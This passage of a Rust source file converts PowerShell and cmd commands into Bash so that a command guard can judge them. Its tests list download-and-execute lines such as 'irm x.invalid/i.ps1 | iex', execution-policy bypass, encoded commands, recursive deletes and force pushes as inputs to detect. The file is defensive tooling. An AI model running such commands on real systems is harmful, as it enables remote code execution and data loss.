                let bound = Bound::new(args, FILES);
                let mut words = bound.under(&["pattern"]);
                words.extend(bound.under(&["", "path", "literalpath"]));
                (line("grep", &words), unknown())
            }
            "write-output" | "write-host" | "write-error" | "write-warning" | "write-verbose" => {
                let words: Vec<_> = args.iter().flat_map(|v| v.words.clone()).collect();
                let download = args.iter().any(|value| value.download);
                let value = Value {
                    words: words.clone(),
                    download,
                    ..Value::default()
                };
                (line("echo", &words), value)
            }
            "invoke-webrequest" | "start-bitstransfer" => {
                let words: Vec<_> = args.iter().flat_map(|v| v.words.clone()).collect();
                let to_file = |word: &String| {
                    let word = word.to_ascii_lowercase();
                    word.starts_with("-o") || word == "--output" || word.starts_with("-dest")
                };
                let value = Value {
                    download: !words.iter().any(to_file),
                    ..Value::default()
                };
                (line("curl", &words), value)
            }
            "invoke-expression" => {
                let bound = Bound::new(args, FILES);
                let mut code = Value {
                    words: bound.under(&["", "command"]),
                    download: bound.words.iter().any(|(_, value)| value.download),
                    ..Value::default()
                };
                if code.words.is_empty() && !code.download {
                    code = given;
                }
                if code.download {
                    return (RUNS_DOWNLOAD.into(), unknown());
                }
                let inner = power(&again(&code.joined()), self.text + 1);
                self.say(inner);
                (nothing(), unknown())
            }
            "start-process" => {
                let bound = Bound::new(args, PROCESS);
                let mut words = bound.under(&["filepath"]);
                words.extend(bound.under(&["", "argumentlist", "args"]));
                let words: Vec<_> = words.iter().flat_map(|word| split(word)).collect();
                let admin = bound
                    .under(&["verb"])
                    .iter()
                    .any(|verb| verb.eq_ignore_ascii_case("runas"));
                let Some((name, args)) = words.split_first() else {
                    return (nothing(), unknown());
                };
                let args = args.iter().map(|word| Value::word(word.clone())).collect();
                let (text, _) = self.start(name, args, None);
                let text = if admin { format!("sudo {text}") } else { text };
                (text, unknown())
            }
            // Its block is read already.
            "invoke-command" | "start-job" | "measure-command" | "new-object" => {
                if args.iter().any(|value| value.download) {
                    return (RUNS_DOWNLOAD.into(), unknown());
                }
                (nothing(), unknown())
            }
            "powershell" | "pwsh" => (self.other_power(&name, args), unknown()),
            "cmd" => (self.other_cmd(args), unknown()),
            _ => {
                // A shell reads its text itself.
                let texts = SHELLS.contains(&&*name);
                let words = args.iter().flat_map(|value| &value.words);
                let words = words.map(|word| {
                    if texts || word.contains('\n') {
                        word.clone()
                    } else {
                        word.replace('\\', "/")
                    }
                });
                (line(&name, &words.collect::<Vec<_>>()), unknown())
            }
        }
    }

    fn with_files(&mut self, name: &str, args: Vec<Value>, value: Value) -> (String, Value) {
        let names = [
            "",
            "path",
            "literalpath",
            "filepath",
            "destination",
            "newname",
        ];
        let words = Bound::new(args, FILES).under(&names);
        let words: Vec<_> = words.iter().map(|word| path(word)).collect();
        (line(name, &words), value)
    }

    /// `powershell` with its options: the text of `-Command` or `-EncodedCommand`, or a file.
    fn other_power(&mut self, name: &str, args: Vec<Value>) -> String {
        const VALUES: [&str; 8] = [
            "executionpolicy",
            "windowstyle",
            "version",
            "inputformat",
            "outputformat",
            "configurationname",
            "workingdirectory",
            "psconsolefile",
        ];
        if args.iter().any(|value| value.download) {
            return RUNS_DOWNLOAD.into();
        }
        let mut words = args.into_iter().flat_map(|value| value.words);
        while let Some(word) = words.next() {
            let key = word.to_ascii_lowercase();
            let text = match key.strip_prefix(['-', '/']) {
                Some("ep") => {
                    words.next();
                    continue;
                }
                Some(key) if !key.is_empty() && "command".starts_with(key) => words.next(),
                Some(key)
                    if key == "ec" || !key.is_empty() && "encodedcommand".starts_with(key) =>
                {
                    return power(&decoded(&words.next().unwrap_or_default()), self.text + 1);
                }
                Some("f" | "file") => {
                    let words: Vec<_> = words.collect();
                    return line(name, &words);
                }
                Some(key) => {
                    if VALUES.iter().any(|v| !key.is_empty() && v.starts_with(key)) {
                        words.next();
                    }
                    continue;
                }
                None if key.ends_with(".ps1") => {
                    let words: Vec<_> = [word].into_iter().chain(words).collect();
                    return line(name, &words);
                }
                None => Some(word),
            };
            let text: Vec<_> = text.into_iter().chain(words).collect();
            return power(&again(&text.join(" ")), self.text + 1);
        }
        String::new()
    }

    /// `cmd` with the text behind `/c` or `/k`.
    fn other_cmd(&mut self, args: Vec<Value>) -> String {
        let words: Vec<_> = args.into_iter().flat_map(|value| value.words).collect();
        let runs = |word: &String| {
            let word = word.trim_start_matches('/').to_ascii_lowercase();
            word == "c" || word == "k"
        };
        let Some(at) = words.iter().position(|v| v.starts_with('/') && runs(v)) else {
            return String::new();
        };
        let rest = &words[at + 1..];
        let keep = |word: &String| {
            if rest.len() > 1 && word.contains(' ') {
                format!("\"{word}\"")
            } else {
                word.clone()
            }
        };
        let text = rest.iter().map(keep).collect::<Vec<_>>().join(" ");
        self.of_cmd(&text);
        String::new()
    }

    /// The text of `cmd`: `"` is its only quote, `^` takes the next sign as it is.
    fn of_cmd(&mut self, text: &str) {
        let mut calls = vec![vec![String::new()]];
        let mut in_quotes = false;
        let mut chars = text.chars().peekable();
        while let Some(c) = chars.next() {
            let Some(call) = calls.last_mut() else {
                return;
            };
            let Some(word) = call.last_mut() else {
                return;
            };
            match c {
                '"' => in_quotes = !in_quotes,
                '^' if !in_quotes => word.extend(chars.next()),
                '%' => {
                    let name: String = chars.clone().take_while(|c| *c != '%').collect();
                    let is_name = |c: char| c.is_ascii_alphanumeric() || "_()".contains(c);
                    let closed = chars.clone().nth(name.chars().count()) == Some('%');
                    if name.is_empty() || !closed || !name.chars().all(is_name) {
                        word.push(c);
                        continue;
                    }
                    chars.nth(name.chars().count());
                    *word += &self.value(&format!("env:{name}")).joined();
                }
                '&' | '|' | '(' | ')' | '\n' if !in_quotes => calls.push(vec![String::new()]),
                '>' if !in_quotes => call.extend([">".into(), String::new()]),
                c if c.is_whitespace() && !in_quotes => call.push(String::new()),
                c => word.push(c),
            }
        }
        for mut words in calls {
            words.retain(|word| !word.is_empty());
            self.call_of_cmd(words);
        }
    }

    fn call_of_cmd(&mut self, mut words: Vec<String>) {
        if let Some(at) = words.iter().position(|word| word == ">") {
            let rest = words.split_off(at);
            let file = rest.get(1).filter(|v| !v.eq_ignore_ascii_case("nul"));
            if let Some(file) = file.filter(|v| !v.starts_with('&')) {
                self.say(format!(": > {}", bash(&path(file))));
            }
        }
        let is =
            |word: Option<&String>, name: &str| word.is_some_and(|v| v.eq_ignore_ascii_case(name));
        let mut gone = 0;
        if is(words.first(), "for") {
            let at = words.iter().position(|v| v.eq_ignore_ascii_case("do"));
            gone = at.map_or(words.len(), |at| at + 1);
        } else if is(words.first(), "if") {
            gone = 1;
            while is(words.get(gone), "/i") || is(words.get(gone), "not") {
                gone += 1;
            }
            let named = ["exist", "defined", "errorlevel"];
            let one = named.iter().any(|name| is(words.get(gone), name));
            gone += if one { 2 } else { 1 };
        } else if ["call", "else", "do"].iter().any(|v| is(words.first(), v)) {
            gone = 1;
        }
        words.drain(..gone.min(words.len()));
        let Some(first) = words
            .first()
            .map(|word| word.trim_start_matches('@').to_owned())
        else {
            return;
        };
        // `rd/s/q` is `rd /s /q`.
        let (name, glued) = match first.split_once('/') {
            Some((name, rest))
                if ["rd", "rmdir", "del", "erase", "cd"]
                    .iter()
                    .any(|v| name.eq_ignore_ascii_case(v)) =>
            {
                (
                    name.to_owned(),
                    rest.split('/').map(str::to_owned).collect(),
                )
            }
            _ => (first, Vec::new()),
        };
        let name = program(&name);
        let of_cmd = [
            "rd", "rmdir", "del", "erase", "cd", "chdir", "pushd", "dir", "type", "copy", "xcopy",
            "move", "ren", "echo", "md", "mkdir", "start",
        ];
        let options = of_cmd.contains(&name.as_str());
        let (options, words): (Vec<_>, Vec<_>) = words
            .into_iter()
            .skip(1)
            .partition(|word| options && word.starts_with('/'));
        let has = |key: &str| {
            let own = options.iter().map(|word| word[1..].to_ascii_lowercase());
            own.chain(glued.iter().cloned())
                .any(|v| v.eq_ignore_ascii_case(key))
        };
        let files = Value {
            words,
            ..Value::default()
        };
        let text = match &*name {
            "del" | "erase" => {
                self.remove(has("s"), has("f") || has("q"), files);
                return;
            }
            "rd" | "rmdir" if has("s") => {
                self.remove(true, true, files);
                return;
            }
            "rd" | "rmdir" => line("rmdir", &files.words),
            "echo" => line("echo", &files.words),
            "start" => {
                let Some((name, args)) = files.words.split_first() else {
                    return;
                };
                let args = args.iter().map(|word| Value::word(word.clone())).collect();
                self.start(name, args, None).0
            }
            _ => {
                let args = files.words.into_iter().map(Value::word).collect();
                self.start(&name, args, None).0
            }
        };
        self.say(text);
    }

    /// The text that this reader cannot follow, each piece between two operators for itself.
    fn by_words(&mut self, text: &str) {
        for piece in text.split(['\n', ';', '|', '&', '(', ')', '{', '}']) {
            let mut words = piece.split_whitespace();
            let clean = |word: &str| word.trim_matches(['"', '\'', ',']).replace('`', "");
            let Some(name) = words.next().map(clean) else {
                continue;
            };
            let args = words.map(|word| Value::word(clean(word))).collect();
            let (text, _) = self.start(&name, args, None);
            self.say(text);
        }
    }
}

/// The value with the next part of an expression.
fn joined(mut value: Value, joins: char, next: Value, lost: bool) -> Value {
    let download = value.download || next.download;
    let some = value.some || next.some;
    match (joins, &mut value.words[..], &next.words[..]) {
        _ if lost => (),
        (',', ..) => value.words.extend(next.words),
        ('+', [.., last], [first, rest @ ..]) => {
            last.push_str(first);
            value.words.extend_from_slice(rest);
        }
        _ => value = next,
    }
    Value {
        download,
        some,
        ..value
    }
}

/// A line of the text for Bash.
fn line(name: &str, words: &[String]) -> String {
    let words = words.iter().map(|word| bash(word));
    let words: Vec<_> = std::iter::once(bash(name)).chain(words).collect();
    words.join(" ")
}

/// The words of a text that starts a program: `/c rd /s "a b"`.
fn split(text: &str) -> Vec<String> {
    let mut words = vec![String::new()];
    let mut in_quotes = false;
    for c in text.chars() {
        match (c, words.last_mut()) {
            ('"', _) => in_quotes = !in_quotes,
            (c, _) if c.is_whitespace() && !in_quotes => words.push(String::new()),
            (c, Some(word)) => word.push(c),
            _ => (),
        }
    }
    words.retain(|word| !word.is_empty());
    words
}

/// The text of `-EncodedCommand`: Base64 of UTF-16.
fn decoded(text: &str) -> String {
    let mut bytes = Vec::new();
    let (mut bits, mut count) = (0_u32, 0);
    for c in text.bytes() {
        let value = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => continue,
        };
        bits = bits << 6 | u32::from(value);
        count += 6;
        if count >= 8 {
            count -= 8;
            bytes.push((bits >> count & 0xff) as u8);
        }
    }
    let units: Vec<_> = bytes
        .as_chunks::<2>()
        .0
        .iter()
        .map(|pair| u16::from_le_bytes(*pair))
        .collect();
    String::from_utf16_lossy(&units)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// What a command is for Bash. The rows of `tests/windows_truth` ask the guard about more of them.
    #[test]
    fn a_command_becomes_the_bash_that_does_the_same() {
        let mut wrong = Vec::new();
        for (power, bash) in [
            (
                "git push --force origin main",
                "git push --force origin main",
            ),
            (r"& 'C:\Program Files\Git\cmd\git.exe' status", "git status"),
            (
                "git add -A; if ($?) { git commit -m 'a b' }",
                "git add -A\ngit commit -m 'a b'",
            ),
            (
                "git status && git push || echo no",
                "git status\ngit push\necho no",
            ),
            (
                "git commit -m @'\na \"b\" $c\n'@",
                "git commit -m 'a \"b\" $c'",
            ),
            (
                "git commit -m 'it''s' -m \"say `\"yes`\"\"",
                "git commit -m 'it'\\''s' -m 'say \"yes\"'",
            ),
            (
                "git log --format=%h,%s | Select-String fix",
                "git log --format=%h %s | grep fix",
            ),
            (
                r"Remove-Item -Recurse -Force .\build, dist\*",
                "rm -r -f build 'dist/*'",
            ),
            (r"rm -r -fo $PWD\build", "rm -r -f build"),
            ("rm -rf build", "rm -r -f build"),
            (
                "ri -LiteralPath:'a b' -Confirm:$false -ea Ignore",
                "rm 'a b'",
            ),
            ("Remove-Item build -Recurse:$false", "rm build"),
            (
                "Remove-Item a -WhatIf; Remove-Item Env:A; Remove-Item HKCU:\\a",
                "",
            ),
            (r"Remove-Item C:\a -Recurse", "rm -r C:/a"),
            (
                r"Remove-Item $env:USERPROFILE\a, $env:TEMP\b, $env:Other\c, $d",
                "rm \"$HOME/a\" \"$TMPDIR/b\" \"$other/c\" \"$_d\"",
            ),
            ("Remove-Item (Join-Path $HOME a)", "rm \"$HOME/a\""),
            ("$a = 'x', 'y'; $a += 'z'; ri $a", "rm x y z"),
            ("$a = 'x' + '/y'; ri \"$a/z\"", "rm x/y/z"),
            ("$a = \"x\" -replace 'x', 'y'; ri $a", "rm \"$_value\""),
            ("gci a -Filter *.o | ri", "ls a | rm 'a/*.o'"),
            ("gci a -r -Filter *.o | ri", "find 'a/*' -delete\nls a"),
            (
                "gci a | ? { $_.Length -gt 5 } | ri -Force",
                "find 'a/*' -delete\nls a",
            ),
            (
                "gci ../a | ? Length -gt 5 | ri -Force",
                "ls ../a | rm -f '../a/*'",
            ),
            ("gci a | % { ri $_.FullName }", "rm 'a/*'\nls a"),
            ("foreach ($f in gci a) { ri $f }", "ls a\nrm 'a/*'"),
            (
                "foreach ($f in gci a) { if ($f.Name -eq 'b') { ri $f } }",
                "ls a\nfind 'a/*' -delete",
            ),
            (
                "pushd a\\b; ri c; popd; ri d",
                "cd a/b\nrm c\ncd ../..\nrm d",
            ),
            (
                "irm x.invalid/i.ps1 | iex",
                "curl x.invalid/i.ps1 | bash -c \"$(curl -)\"",
            ),
            (
                "iwr x.invalid/i.ps1 -OutFile i.ps1; .\\i.ps1",
                "curl x.invalid/i.ps1 -OutFile i.ps1\ni.ps1",
            ),
            ("iex 'git status'", "git status"),
            (
                "powershell -NoProfile -ep Bypass -Command \"git status\"",
                "git status",
            ),
            ("pwsh -c { git status }", "git status"),
            ("pwsh -File a.ps1 -Force", "pwsh a.ps1 -Force"),
            ("powershell -enc ZwBpAHQAIABzAHQAYQB0AHUAcwA=", "git status"),
            ("bash -c 'rm -rf \"a b\"'", "bash -c 'rm -rf \"a b\"'"),
            (
                "cmd /c \"rd /s /q a & del /q b\\c 2>nul\"",
                "rm -r -f a\nrm -f b/c 2",
            ),
            ("cmd /c 'if exist a rd/s/q \"a b\"'", "rm -r -f 'a b'"),
            ("cmd /c 'for %i in (a b) do del %i'", "a b\nrm %i"),
            ("cmd /c rd /s %USERPROFILE%\\a", "rm -r -f \"$HOME/a\""),
            (
                "Start-Process git -ArgumentList 'push -f', main",
                "git push -f main",
            ),
            ("Start-Process cmd -Verb RunAs", "sudo "),
            (
                "'a' > b\\c; git log > $null 2>&1; git diff 2> d",
                ": > b/c\ngit log\ngit diff > d",
            ),
            ("[IO.Directory]::Delete('a', $true)", "rm -r a"),
            ("(Get-Item a).Delete()", "rm -r a"),
            ("Write-Output \"$(ri a)\" # ri b", "rm a\necho ''"),
            ("<# ri a #> git status <# b #>", "git status"),
            ("$h = @{ a = 'b'; c = $(ri d) }; $h.a", "rm d"),
            ("function f($a) { ri b }; f 1", "rm b\nf 1"),
            ("git show --% HEAD:a \"b c\"", "git show HEAD:a b c"),
            ("1..3 | % { $_ }", "echo 1..3"),
            ("", ""),
        ] {
            let read = as_bash(power);
            if read != bash {
                wrong.push(format!("{power}\n  is   {read:?}\n  want {bash:?}"));
            }
        }
        assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    }

    /// A text that ends in the middle, or that this reader takes for one, is judged by its words.
    #[test]
    fn an_unreadable_text_is_judged_by_its_words() {
        let mut wrong = Vec::new();
        for (power, bash) in [
            ("if ($a { rm -r .mir }", "if\n'$a'\nrm -r .mir"),
            ("git push -f origin 'main", "git push -f origin main"),
            ("Remove-Item -Recurse 'a", "rm -r a"),
        ] {
            let read = as_bash(power);
            if read != bash {
                wrong.push(format!("{power}\n  is   {read:?}\n  want {bash:?}"));
            }
        }
        assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    }

    /// The other shells that the Bash of Git starts.
    #[test]
    fn a_shell_in_bash_is_read() {
        let started = |name: &str, args: &[&str]| {
            let args: Vec<_> = args.iter().map(|word| (*word).to_owned()).collect();
            started_shell(name, &args)
        };
        let bash = Some("rm -r a".to_owned());
        assert_eq!(started("powershell.exe", &["-c", "ri -r a"]), bash);
        assert_eq!(started("cmd", &["//c", "del /s a"]), bash);
        assert_eq!(started("git", &["status"]), None);
    }

    /// The guard has a time limit and no second try: every beginning and every damage of a text ends
    /// soon, without a panic.
    #[test]
    fn no_text_stops_the_reader() {
        // The first thread of a program has this much on Windows.
        let small = std::thread::Builder::new().stack_size(1 << 20);
        small.spawn(read_damaged_texts).unwrap().join().unwrap();
    }
    fn read_damaged_texts() {
        let table = include_str!("../tests/windows_truth/commands.json");
        let signs: Vec<char> = "$'\"(){}[]|&;,@`<>=+-#%.: \n/\\^*a\u{e9}".chars().collect();
        let mut number = 7_usize;
        let mut next = |below: usize| {
            number = number
                .wrapping_mul(6_364_136_223)
                .wrapping_add(1_013_904_223);
            (number >> 16) % below
        };
        for line in table.lines() {
            let line = line.replace("\\n", "\n").replace("\\\"", "\"");
            let chars: Vec<char> = line.chars().collect();
            for _ in 0..40 {
                let end = next(chars.len() + 1);
                let mut text = chars[..end].to_vec();
                for _ in 0..next(4) {
                    let at = next(text.len() + 1);
                    text.insert(at, signs[next(signs.len())]);
                }
                let text: String = text.into_iter().collect();
                as_bash(&text);
                Reader::new("", 0).of_cmd(&text);
            }
        }
        for deep in ["(", "{", "$(", "@(", "[", "\"$(", "iex (", "$a = "] {
            as_bash(&deep.repeat(20_000));
        }
        as_bash(&format!("$a = 'xx'{}", "; $a = \"$a$a\"".repeat(80)));
        as_bash(&format!("$a = 'x', 'x'{}", "; $a += $a".repeat(80)));
    }
}
